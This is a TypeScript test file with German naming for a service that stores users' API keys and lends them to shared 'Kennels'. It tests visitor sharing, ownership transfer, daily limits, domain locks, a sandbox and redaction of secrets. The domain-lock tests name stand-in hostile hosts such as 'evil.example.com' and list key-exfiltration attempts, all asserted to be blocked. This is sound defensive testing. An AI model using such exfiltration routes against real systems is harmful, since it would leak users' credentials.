            'Besitzer-Schluessel im eigenen Kennel fehlt',
        );
        // K_C gehoert C (ohne Schluessel): weder B noch A selbst noch anonym bekommen dort As Besucher-Schluessel.
        this.netz.aufrufe.length = 0;
        for (const ctx of [this.als(this.B), this.als(null)]) {
            const fremd = await this.lauf(SchluesselTests.K_C, ctx);
            SchluesselTests.erwarte(
                fremd.status !== 'ok' && (fremd.fehler ?? '').includes(`schluessel_fehlt:${ALIAS}`),
                `fremder Kennel: ${fremd.status}`,
            );
        }
        SchluesselTests.erwarte(this.netz.aufrufe.length === 0, 'im fremden Kennel wurde gerufen');
        // A selbst im fremden Kennel: sein EIGENER Schluessel (Schritt 1), nicht als Besucher-Freigabe.
        const aFremd = SchluesselTests.ok(await this.lauf(SchluesselTests.K_C, this.als(this.A)));
        SchluesselTests.erwarte(aFremd.herkunft === 'eigener', `A im fremden Kennel: ${aFremd.herkunft}`);
        const zaehler = (await this.keyStore.list(this.A, this.uhr.jetzt))[0].besucherHeute;
        SchluesselTests.erwarte(zaehler === 1, `Besucher-Zaehler ${zaehler} statt 1 (nur der Lauf von B in K_A)`);
    }

    private async nurIchFall(): Promise<void> {
        await this.leeren();
        await this.setze(this.A, { nutzung: 'nur_ich' });
        for (const ctx of [this.als(this.B), this.als(null)]) {
            const lauf = await this.lauf(SchluesselTests.K_A, ctx);
            SchluesselTests.erwarte(
                lauf.status !== 'ok' && (lauf.fehler ?? '').includes(`schluessel_fehlt:${ALIAS}`),
                `nur_ich fuer Besucher: ${lauf.status}`,
            );
        }
        SchluesselTests.erwarte(this.netz.aufrufe.length === 0, 'nur_ich wurde fuer Besucher gesendet');
        SchluesselTests.erwarte(
            SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(this.A))).herkunft === 'eigener',
            'Besitzer selbst',
        );
    }

    /** H1: Wer einen Kennel uebertragen bekommt, zahlt mit seinen Besucher-Schluesseln erst nach eigener Bestaetigung. */
    private async uebertragungFall(kennels: TestKennels): Promise<void> {
        await this.leeren();
        const ctrl = this.deps.kennelsController;
        // A legt an (bestaetigt), C hat einen Besucher-Schluessel; A uebertraegt an C wie grant_access role=owner.
        const erste = await kennels.kennel({
            id: SchluesselTests.K_UEBERTRAGEN,
            dogIds: ['base:SchlTestDog'],
            visibility: 'public',
            ownerId: this.A,
            besucherSchluesselVon: this.A,
        });
        const c = await this.setze(this.C, { nutzung: 'besucher' });
        const uebertragen = await ctrl.save({ id: SchluesselTests.K_UEBERTRAGEN, ownerId: this.C });
        SchluesselTests.erwarte(uebertragen.ok, `Uebertragung: ${uebertragen.error}`);
        const kopf = (await ctrl.getById(SchluesselTests.K_UEBERTRAGEN)).data as unknown as Record<string, unknown>;
        SchluesselTests.erwarte(
            kopf.ownerId === this.C && kopf.besucherSchluesselVon === null,
            `nach Uebertragung: ${kopf.besucherSchluesselVon}`,
        );
        for (const ctx of [this.als(this.B), this.als(null)]) {
            const lauf = await this.lauf(SchluesselTests.K_UEBERTRAGEN, ctx);
            SchluesselTests.erwarte(
                lauf.status !== 'ok' && (lauf.fehler ?? '').includes(`schluessel_fehlt:${ALIAS}`),
                `ohne Bestaetigung: ${lauf.status}`,
            );
        }
        SchluesselTests.erwarte(this.netz.aufrufe.length === 0, 'ohne Bestaetigung wurde gerufen');
        // Ein Editor oder Fremder kann nicht fuer C bestaetigen (MCP update_kennel).
        const tool = getKennelTools().find((t) => t.name === 'update_kennel')!;
        const deps = this.deps.toolDepsFor(this.handler());
        const ctxVon = (id: string): AuthCtx => ({ user: { id, email: `${id}@test.invalid`, name: null }, isSuperUser: false });
        const fremd = await tool.handler({ id: SchluesselTests.K_UEBERTRAGEN, besucherSchluessel: true }, ctxVon(this.B), deps);
        SchluesselTests.erwarte(!!fremd.isError, 'ein Fremder hat bestaetigt');
        // C bestaetigt per Schalter.
        const bestaetigt = await tool.handler({ id: SchluesselTests.K_UEBERTRAGEN, besucherSchluessel: true }, ctxVon(this.C), deps);
        SchluesselTests.erwarte(!bestaetigt.isError, `Bestaetigung: ${String(bestaetigt.content[0]?.text)}`);
        const nachher = SchluesselTests.ok(await this.lauf(SchluesselTests.K_UEBERTRAGEN, this.als(this.B)));
        SchluesselTests.erwarte(
            nachher.herkunft === 'besitzer' && this.netz.werte().at(-1) === c.secret,
            'nach Bestaetigung nicht mit Cs Schluessel',
        );
        // Abgabe (release_ownership) und eine zweite Uebertragung leeren wieder.
        await ctrl.save({ id: SchluesselTests.K_UEBERTRAGEN, ownerId: this.A });
        const wieder = (await ctrl.getById(SchluesselTests.K_UEBERTRAGEN)).data as unknown as Record<string, unknown>;
        SchluesselTests.erwarte(wieder.besucherSchluesselVon === null, 'zweite Uebertragung hat nicht geleert');
        await this.setze(this.A, { nutzung: 'besucher' });
        const ohne = await this.lauf(SchluesselTests.K_UEBERTRAGEN, this.als(this.B));
        SchluesselTests.erwarte(ohne.status !== 'ok', 'Rueckuebertragung ohne Bestaetigung lief mit Besucher-Schluessel');
        // Speichern ueber die GUID der ersten (damals bestaetigten) Version holt die Bestaetigung nicht zurueck.
        const ueberAlt = await ctrl.save({ id: erste.versionId, description: 'ueber die alte GUID' });
        SchluesselTests.erwarte(ueberAlt.ok, `Speichern ueber alte GUID: ${ueberAlt.error}`);
        const nachAlt = (await ctrl.getById(SchluesselTests.K_UEBERTRAGEN)).data as unknown as Record<string, unknown>;
        SchluesselTests.erwarte(nachAlt.besucherSchluesselVon === null, `alte GUID hat bestaetigt: ${nachAlt.besucherSchluesselVon}`);
        const nochOhne = await this.lauf(SchluesselTests.K_UEBERTRAGEN, this.als(this.B));
        SchluesselTests.erwarte(nochOhne.status !== 'ok', 'alte GUID: Besucher-Schluessel ohne Bestaetigung');
        // Eigenes Speichern des Besitzers bestaetigt (MCP update_kennel ohne Schalter).
        const gespeichert = await tool.handler(
            { id: SchluesselTests.K_UEBERTRAGEN, description: 'von A gespeichert' },
            ctxVon(this.A),
            deps,
        );
        SchluesselTests.erwarte(!gespeichert.isError, `Speichern: ${String(gespeichert.content[0]?.text)}`);
        SchluesselTests.erwarte(
            SchluesselTests.ok(await this.lauf(SchluesselTests.K_UEBERTRAGEN, this.als(this.B))).herkunft === 'besitzer',
            'eigenes Speichern hat nicht bestaetigt',
        );
    }

    /** H1: nur die Kopfversion — eine alte Version per GUID bekommt keinen Besucher-Schluessel. */
    private async versionFall(kennels: TestKennels): Promise<void> {
        await this.leeren();
        const ctrl = this.deps.kennelsController;
        const erste = await kennels.kennel({
            id: SchluesselTests.K_VERSION,
            dogIds: ['base:SchlTestDog'],
            visibility: 'public',
            ownerId: this.A,
            besucherSchluesselVon: this.A,
        });
        await ctrl.save({ id: SchluesselTests.K_VERSION, description: 'zweite Version', besucherSchluesselVon: this.A });
        await this.setze(this.A, { nutzung: 'besucher' });
        const kopf = SchluesselTests.ok(await this.lauf(SchluesselTests.K_VERSION, this.als(this.B)));
        SchluesselTests.erwarte(kopf.herkunft === 'besitzer', `Kopf: ${kopf.herkunft}`);
        const alt = await this.lauf(erste.versionId, this.als(this.B));
        SchluesselTests.erwarte(
            alt.status !== 'ok' && (alt.fehler ?? '').includes(`schluessel_fehlt:${ALIAS}`),
            `alte Version: ${alt.status} ${alt.fehler}`,
        );
        // Der eigene Schluessel des Ausfuehrenden gilt auch in der alten Version (Schritt 1 ist nicht betroffen).
        await this.setze(this.B);
        SchluesselTests.erwarte(
            SchluesselTests.ok(await this.lauf(erste.versionId, this.als(this.B))).herkunft === 'eigener',
            'eigener Schluessel in alter Version',
        );
    }

    private async anonymFall(): Promise<void> {
        await this.leeren();
        // B hat einen eigenen — anonym zaehlt er nicht (anonym beginnt bei Schritt 2).
        await this.setze(this.B);
        const a = await this.setze(this.A, { nutzung: 'besucher' });
        const anonym = await this.lauf(SchluesselTests.K_A, this.als(null));
        SchluesselTests.erwarte(
            SchluesselTests.ok(anonym).herkunft === 'besitzer' && this.netz.werte().at(-1) === a.secret,
            'anonym nicht ueber den Besitzer',
        );
        SchluesselTests.erwarte(anonym.persoenlich.length === 0, `Lauf persoenlich: ${anonym.persoenlich}`);
        const superUser = await this.lauf(SchluesselTests.K_A, { userId: null, isSuperUser: true });
        SchluesselTests.erwarte(SchluesselTests.ok(superUser).herkunft === 'besitzer', 'Super-User ohne Nutzer nicht wie anonym');
        const gescopt = await this.lauf(SchluesselTests.K_A, { userId: `${this.B}:dog:xyz`, isSuperUser: false });
        SchluesselTests.erwarte(SchluesselTests.ok(gescopt).herkunft === 'besitzer', 'gescopte Identitaet bekam den eigenen Schluessel');
        const mitNutzer = await this.lauf(SchluesselTests.K_A, this.als(this.B));
        SchluesselTests.erwarte(
            SchluesselTests.ok(mitNutzer).herkunft === 'eigener' && mitNutzer.persoenlich.length === 0,
            'angemeldet: eigener, geteilt',
        );
    }

    private async tageslimitFall(): Promise<void> {
        await this.leeren();
        await this.setze(this.A, { nutzung: 'besucher', tageslimitBesucher: 2 });
        // 23:30 Berlin am 14.12. (22:30 UTC).
        this.uhr.jetzt = new Date('2026-12-14T22:30:00Z');
        for (let i = 0; i < 2; i++) SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(this.B)));
        const voll = await this.lauf(SchluesselTests.K_A, this.als(null));
        SchluesselTests.erwarte(
            voll.status !== 'ok' && (voll.fehler ?? '').includes(`schluessel_fehlt:${ALIAS}`),
            `Limit nicht gegriffen: ${voll.status}`,
        );
        SchluesselTests.erwarte(this.netz.aufrufe.length === 2, `${this.netz.aufrufe.length} Aufrufe statt 2`);
        // Der Besitzer selbst laeuft weiter (eigener, kein Besucher-Aufruf).
        SchluesselTests.erwarte(
            SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(this.A))).herkunft === 'eigener',
            'Besitzer gesperrt',
        );
        let sicht = (await this.keyStore.list(this.A, this.uhr.jetzt))[0];
        SchluesselTests.erwarte(sicht.besucherHeute === 2, `besucherHeute ${sicht.besucherHeute}`);
        // 23:59 UTC ist noch der 14. in UTC, in Berlin schon der 15. (00:59) — der Zaehler beginnt neu.
        this.uhr.jetzt = new Date('2026-12-14T23:59:00Z');
        SchluesselTests.erwarte(besucherTagVon(this.uhr.jetzt) === '2026-12-15', `Berliner Tag ${besucherTagVon(this.uhr.jetzt)}`);
        sicht = (await this.keyStore.list(this.A, this.uhr.jetzt))[0];
        SchluesselTests.erwarte(sicht.besucherHeute === 0, `nach Mitternacht besucherHeute ${sicht.besucherHeute}`);
        SchluesselTests.erwarte(
            SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(this.B))).herkunft === 'besitzer',
            'nach Mitternacht gesperrt',
        );
        sicht = (await this.keyStore.list(this.A, this.uhr.jetzt))[0];
        SchluesselTests.erwarte(sicht.besucherHeute === 1, `neuer Tag besucherHeute ${sicht.besucherHeute}`);
        // Eine Stunde vor Berliner Mitternacht des 15. zaehlt noch der 15.
        this.uhr.jetzt = new Date('2026-12-15T22:30:00Z');
        SchluesselTests.erwarte(besucherTagVon(this.uhr.jetzt) === '2026-12-15', 'Berliner Tag 15. abends');
        this.uhr.jetzt = new Date('2026-12-14T10:00:00Z');
    }

    private async zaehlerFall(): Promise<void> {
        await this.leeren();
        const a = await this.setze(this.A, { nutzung: 'besucher', tageslimitBesucher: 3 });
        const jetzt = new Date('2026-12-14T12:00:00Z');
        const zeile = { id: a.id };
        const gleichzeitig = await Promise.all(Array.from({ length: 6 }, () => this.keyStore.zaehleBesucher(zeile, jetzt)));
        const erlaubt = gleichzeitig.filter(Boolean).length;
        SchluesselTests.erwarte(erlaubt === 3, `${erlaubt} von 6 gleichzeitigen Aufrufen durchgelassen (Limit 3)`);
        // Erste Aufrufe eines neuen Tages gleichzeitig: keiner wird faelschlich abgelehnt, das Limit haelt.
        const neuerTag = new Date('2026-12-15T12:00:00Z');
        const amMorgen = await Promise.all(Array.from({ length: 2 }, () => this.keyStore.zaehleBesucher(zeile, neuerTag)));
        SchluesselTests.erwarte(amMorgen.every(Boolean), `neuer Tag, zwei gleichzeitige: ${amMorgen}`);
        // Das Limit gilt aus der Datenbank: senkt der Besitzer es mitten im Lauf, greift es beim naechsten Aufruf.
        await this.keyStore.set(this.A, { id: a.id, tageslimitBesucher: 2 });
        SchluesselTests.erwarte((await this.keyStore.zaehleBesucher(zeile, neuerTag)) === false, 'gesenktes Limit nicht sofort');
        await this.keyStore.set(this.A, { id: a.id, tageslimitBesucher: 4 });
        SchluesselTests.erwarte((await this.keyStore.zaehleBesucher(zeile, neuerTag)) === true, 'erhoehtes Limit nicht sofort');
        // Nimmt der Besitzer die Freigabe zurueck, zaehlt (und gilt) nichts mehr — auch ohne Limit.
        await this.keyStore.set(this.A, { id: a.id, nutzung: 'nur_ich', tageslimitBesucher: null });
        SchluesselTests.erwarte(
            (await this.keyStore.zaehleBesucher({ id: a.id }, new Date('2026-12-16T12:00:00Z'))) === false,
            'Zaehler ohne Freigabe',
        );
        // Wieder besucher ohne Angabe: der Standard 500 (M3), nicht unbegrenzt.
        const standard = await this.keyStore.set(this.A, { id: a.id, nutzung: 'besucher' });
        SchluesselTests.erwarte(
            standard.tageslimitBesucher === 500 && standard.besucherLimit === '500 per day (Europe/Berlin)',
            `Standard: ${standard.tageslimitBesucher} ${standard.besucherLimit}`,
        );
        // Ausdruecklich unbegrenzt (0): zaehlt nur (Anzeige), ueber jedes Limit hinaus.
        await this.keyStore.set(this.A, { id: a.id, tageslimitBesucher: 0 });
        for (let i = 0; i < 4; i++) await this.keyStore.zaehleBesucher({ id: a.id }, new Date('2026-12-17T12:00:00Z'));
        const sicht = (await this.keyStore.list(this.A, new Date('2026-12-17T12:00:00Z')))[0];
        SchluesselTests.erwarte(sicht.besucherHeute === 4, `unbegrenzt besucherHeute ${sicht.besucherHeute}`);
        // Neuer besucher-Schluessel ohne Limit: 500; nur_ich ohne Limit: keins.
        const frisch = await this.setze(this.B, { nutzung: 'besucher' });
        const nurIch = await this.setze(this.B, {});
        const ansichten = await this.keyStore.list(this.B);
        const limitVon = (id: string) => ansichten.find((k) => k.id === id)?.tageslimitBesucher;
        SchluesselTests.erwarte(limitVon(frisch.id) === 500 && limitVon(nurIch.id) === null, 'Standard beim Anlegen');
        // Eine 0 an einem nur_ich-Schluessel ueberlebt nicht: der spaetere Wechsel auf besucher bekommt den Standard.
        const nullBeiNurIch = await this.keyStore.set(this.B, { id: nurIch.id, tageslimitBesucher: 0 });
        SchluesselTests.erwarte(nullBeiNurIch.tageslimitBesucher === null, `nur_ich mit 0: ${nullBeiNurIch.tageslimitBesucher}`);
        const gewechselt = await this.keyStore.set(this.B, { id: nurIch.id, nutzung: 'besucher' });
        SchluesselTests.erwarte(gewechselt.tageslimitBesucher === 500, `Wechsel auf besucher: ${gewechselt.tageslimitBesucher}`);
    }

    // --- 8. Echte Base-Dogs ---

    /** WebcamRetriever (dogs-webcams >= 0.4.0) aus der Boot-Map, mit einem Query-Lieferanten fuer seinen Pakt. */
    private webcamKlassen(): { webcam: new () => Dog<unknown>; query: new () => Dog<unknown> } {
        const webcam = this.deps.baseDogsMap.get('WebcamRetriever') as (new () => Dog<unknown>) | undefined;
        if (!webcam) throw new Error('WebcamRetriever nicht geladen (dogs-webcams fehlt in der Config)');
        const pakt = (new webcam() as unknown as { required: Array<new () => Dog<unknown>> }).required[0];
        const query = class SchlWebcamQuery extends (pakt as unknown as new () => Dog<Record<string, string>>) {
            get name(): string {
                return 'SchlWebcamQuery';
            }
            get required() {
                return [];
            }
            get optional() {
                return [];
            }
            protected yieldCollectorFactory = async (): Promise<Record<string, string>> => ({ lat: '52.1', lng: '8.7' });
        } as unknown as new () => Dog<unknown>;
        return { webcam, query };
    }

    private async ohneSchluesselFall(kennels: TestKennels): Promise<void> {
        await this.leeren();
        const { webcam, query } = this.webcamKlassen();
        this.baseDogs.set('SchlWebcamQuery', query as never);
        SchluesselTests.erwarte(this.baseDogs.get('WebcamRetriever') === webcam, 'WebcamRetriever nicht in der Map');
        await kennels.kennel({
            id: SchluesselTests.K_WEBCAM,
            dogIds: ['base:WebcamRetriever', 'base:SchlWebcamQuery'],
            visibility: 'public',
            ownerId: this.A,
            besucherSchluesselVon: this.A,
        });
        for (const ctx of [this.als(this.B), this.als(null)]) {
            const lauf = await this.lauf(SchluesselTests.K_WEBCAM, ctx);
            const fehler = lauf.fehler ?? '';
            SchluesselTests.erwarte(lauf.status !== 'ok', 'WebcamRetriever lief ohne Schluessel');
            for (const teil of ['schluessel_fehlt:windy', 'Keys & connections', 'set_key']) {
                SchluesselTests.erwarte(fehler.includes(teil), `Meldung ohne "${teil}": ${fehler}`);
            }
        }
        SchluesselTests.erwarte(this.netz.aufrufe.length === 0, 'ohne Schluessel wurde gerufen');
    }

    private async webcamFall(): Promise<void> {
        await this.leeren();
        const secret = this.geheimnis('windy');
        await this.keyStore.set(this.B, { alias: 'windy', secret, allowedDomains: ['api.windy.com'] });
        const lauf = await this.lauf(SchluesselTests.K_WEBCAM, this.als(this.B));
        if (lauf.status !== 'ok') throw new Error(`Webcam-Lauf: ${lauf.status} ${lauf.fehler}`);
        const aufruf = this.netz.aufrufe.at(-1);
        SchluesselTests.erwarte(
            aufruf?.url.hostname === 'api.windy.com' && aufruf.headers['x-windy-api-key'] === secret,
            'Wert nicht serverseitig eingesetzt',
        );
        const ergebnis = JSON.stringify(lauf.ergebnis);
        SchluesselTests.erwarte(
            ergebnis.includes('[redacted:key]') && !ergebnis.includes(secret),
            `Ergebnis traegt den Wert: ${ergebnis.slice(0, 200)}`,
        );
        SchluesselTests.erwarte(lauf.persoenlich.length === 0, 'Webcam-Lauf persoenlich');
    }

    // --- 9. Domainsperre ---

    private async domainFall(): Promise<void> {
        await this.leeren();
        // Der Schluessel erlaubt mehr als der Dog verlangt: andere.schluessel.test bleibt trotzdem gesperrt.
        await this.setze(this.A, {}, [HOST, 'andere.schluessel.test', '*.schluessel.test', 'evil.example.com', '10.0.0.5'].slice(0, 3));
        const lauf = await this.lauf(SchluesselTests.K_ANGRIFF, this.als(this.A));
        const r = lauf.ergebnis as Record<string, string> | null;
        if (!r) throw new Error(`Angriffs-Lauf: ${lauf.status} ${lauf.fehler}`);
        const erwartet: Record<string, string> = {
            fremderHost: 'domain_not_allowed',
            hostNurImSchluessel: 'domain_not_allowed',
            privatesNetz: 'domain_not_allowed',
            ipLiteral: 'domain_not_allowed',
            http: 'schluessel_fehler',
            port: 'schluessel_fehler',
            zugangsdaten: 'schluessel_fehler',
            platzhalterImHost: 'schluessel_fehler',
            fremderAlias: 'schluessel_fehler',
            ohnePlatzhalter: 'schluessel_fehler',
            zweiterPlatzhalter: 'schluessel_fehler',
            platzhalterImBody: 'schluessel_fehler',
            umleitung: 'weiterleitung_abgelehnt',
            kaputt: 'schluessel_fehler',
        };
        // N5: der Netzfehler nennt nur die Art — weder Adresse noch Port noch den Text des Netz-Stacks.
        SchluesselTests.erwarte(
            r.kaputt.endsWith('failed: network_error') && !/10\.9\.8\.7|8443|ECONNREFUSED/.test(r.kaputt),
            `Netzfehler-Text: ${r.kaputt}`,
        );
        for (const [name, code] of Object.entries(erwartet)) {
            SchluesselTests.erwarte((r[name] ?? '').startsWith(`${code}|`), `${name}: ${r[name]}`);
        }
        // Gesendet wurde nur an den erlaubten Host (Umleitung und kaputt) — nie an einen gesperrten.
        const hosts = new Set(this.netz.aufrufe.map((a) => a.url.hostname));
        SchluesselTests.erwarte(
            hosts.size === 1 && hosts.has(HOST) && this.netz.aufrufe.length === 2,
            `gesendet an: ${[...hosts]} (${this.netz.aufrufe.length})`,
        );
        SchluesselTests.erwarte(!this.netz.aufgeloest.includes('evil.example.com'), 'fremder Host wurde aufgeloest');
        // Nach dem Lauf ist der Schluessel tot.
        const spaet = await SchlAngriffDog.aufgehoben?.fetch(`https://${HOST}/?k={{key:${ALIAS}}}`).then(
            () => 'durchgelassen',
            (err: unknown) => (err instanceof SchluesselFehler ? err.code : String(err)),
        );
        SchluesselTests.erwarte(spaet === 'lauf_beendet', `nach dem Lauf: ${spaet}`);
    }

    private async deklarationFall(): Promise<void> {
        await this.leeren();
        await this.setze(this.A, { nutzung: 'besucher' });
        const neugier = await this.lauf(SchluesselTests.K_NEUGIER, this.als(this.A));
        SchluesselTests.erwarte(neugier.ergebnis === 'null', `Dog ohne Anmeldung bekam: ${String(neugier.ergebnis)}`);
        // Ein Schluessel, der die Domain des Dogs nicht deckt, wird nicht genommen.
        await this.leeren();
        await this.setze(this.B, {}, ['andere.schluessel.test']);
        const ungedeckt = await this.lauf(SchluesselTests.K_A, this.als(this.B));
        SchluesselTests.erwarte(ungedeckt.status !== 'ok' && this.netz.aufrufe.length === 0, 'ungedeckter Schluessel genommen');
        // Unter zwei eigenen nimmt der Lauf den aeltesten, der deckt.
        const passend = await this.setze(this.B, {}, ['*.schluessel.test']);
        await this.setze(this.B, {}, [HOST]);
        SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(this.B)));
        SchluesselTests.erwarte(this.netz.werte().at(-1) === passend.secret, 'nicht der aelteste passende');
    }

    // --- 10. Sandbox ---

    private async sandboxFall(): Promise<void> {
        await this.leeren();
        const nurX = await this.setze(this.A, {}, ['x.schluessel.test']);
        const nurY = await this.setze(this.A, {}, ['y.schluessel.test']);
        const cap = new KeysCapability(this.keyStore, this.netz);
        const hole = async (host: string) => {
            const run = new KeyRunState();
            return cap
                .fetch(this.als(this.A), run, `https://${host}/s`, { headers: { 'x-api-key': `{{key:${ALIAS}}}` } })
                .then((res) => {
                    this.ausgaben.push(JSON.stringify(res));
                    return this.netz.werte().at(-1);
                })
                .catch((err: Error) => `fehler:${err.message}`);
        };
        SchluesselTests.erwarte((await hole('y.schluessel.test')) === nurY.secret, 'Host y nicht mit dem zweiten');
        SchluesselTests.erwarte((await hole('x.schluessel.test')) === nurX.secret, 'Host x nicht mit dem ersten');
        SchluesselTests.erwarte((await hole('z.schluessel.test')) === 'fehler:domain_not_allowed', 'Host z nicht gesperrt');
        // Ein Besucher-Schluessel gilt in der Sandbox nie fuer andere (Sandbox bleibt beim Runner).
        await this.keyStore.set(this.A, { id: nurY.id, nutzung: 'besucher' });
        const fremd = await cap
            .fetch(
                { userId: this.B, isSuperUser: false, kennelOwnerId: this.A, kennelLineageId: SchluesselTests.K_A },
                new KeyRunState(),
                'https://y.schluessel.test/s',
                {
                    headers: { 'x-api-key': `{{key:${ALIAS}}}` },
                },
            )
            .then(
                () => 'durchgelassen',
                (err: Error) => err.message,
            );
        SchluesselTests.erwarte(fremd === `key_not_found:${ALIAS}`, `Sandbox fuer Besucher: ${fremd}`);
    }

    private async fingerabdruckFall(): Promise<void> {
        const wert = this.geheimnis('fp');
        const a = this.keyStore.fingerabdruck(wert);
        const b = this.keyStore.fingerabdruck(wert);
        const c = this.keyStore.fingerabdruck(this.geheimnis('fp2'));
        SchluesselTests.erwarte(/^[0-9a-f]{16}$/.test(a) && a === b && a !== c, `Fingerabdruecke ${a} ${b} ${c}`);
        SchluesselTests.erwarte(!wert.includes(a) && !a.includes(wert.slice(-4)), 'Fingerabdruck verraet den Wert');
        const anderer = new KeyStoreService(this.prisma, MasterKeyring.fromKeys({ 1: randomBytes(32) }));
        SchluesselTests.erwarte(anderer.fingerabdruck(wert) !== a, 'Fingerabdruck ohne Master-Key nachrechenbar');
    }

    // --- 11. Leck ---

    private async leckFall(): Promise<void> {
        await this.leeren();
        const a = await this.setze(this.A, { nutzung: 'besucher' });
        const lauf = SchluesselTests.ok(await this.lauf(SchluesselTests.K_A, this.als(null)));
        SchluesselTests.erwarte(
            lauf.echoKopf === '[redacted:key]' && lauf.body.includes('[redacted:key]'),
            `Spiegel nicht bereinigt: ${lauf.echoKopf}`,
        );
        SchluesselTests.erwarte(
            JSON.stringify(lauf.keys.sort()) === '["alias","art","fingerabdruck","herkunft"]',
            `eigene Felder: ${lauf.keys}`,
        );
        SchluesselTests.erwarte(lauf.json === `"[schluessel:${ALIAS}]"`, `JSON: ${lauf.json}`);
        // Gespiegelt in anderer Form (PHP-JSON, \u-Escapes, kleine Prozent-Hex, +, HTML-Entities, Base64): auch bereinigt.
        const sonder = `Ab/c+d e&f<"g'h-${randomBytes(6).toString('hex')}`;
        const zustand = new KeyRunState();
        zustand.remember(sonder);
        const url = encodeURIComponent(sonder);
        const formen = [
            sonder,
            url,
            url.replace(/%[0-9A-F]{2}/g, (m) => m.toLowerCase()),
            url.replace(/%20/g, '+'),
            JSON.stringify(sonder).slice(1, -1).replace(/\//g, '\\/'),
            [...sonder].map((c) => (/^[A-Za-z0-9]$/.test(c) ? c : `\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}`)).join(''),
            sonder.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;'),
            Buffer.from(sonder).toString('base64'),
        ];
        for (const form of formen) {
            const aus = zustand.scrubText(`vorne ${form} hinten`);
            SchluesselTests.erwarte(aus === 'vorne [redacted:key] hinten', `Form nicht bereinigt: ${aus.length} Zeichen`);
        }
        SchluesselTests.erwarte(!lauf.inspect.includes(a.secret), 'inspect zeigt den Wert');
        const texte = [...this.ausgaben, ...this.mitschnitt.zeilen];
        for (const geheimnis of this.geheimnisse) {
            for (const text of texte) {
                if (text.includes(geheimnis) || text.includes(encodeURIComponent(geheimnis))) {
                    throw new Error(`Klartext gefunden: ${text.slice(0, 120).replace(geheimnis, '<GEHEIMNIS>')}`);
                }
            }
        }
        SchluesselTests.erwarte(this.ausgaben.length > 20, `zu wenige Ausgaben geprueft (${this.ausgaben.length})`);
    }
}
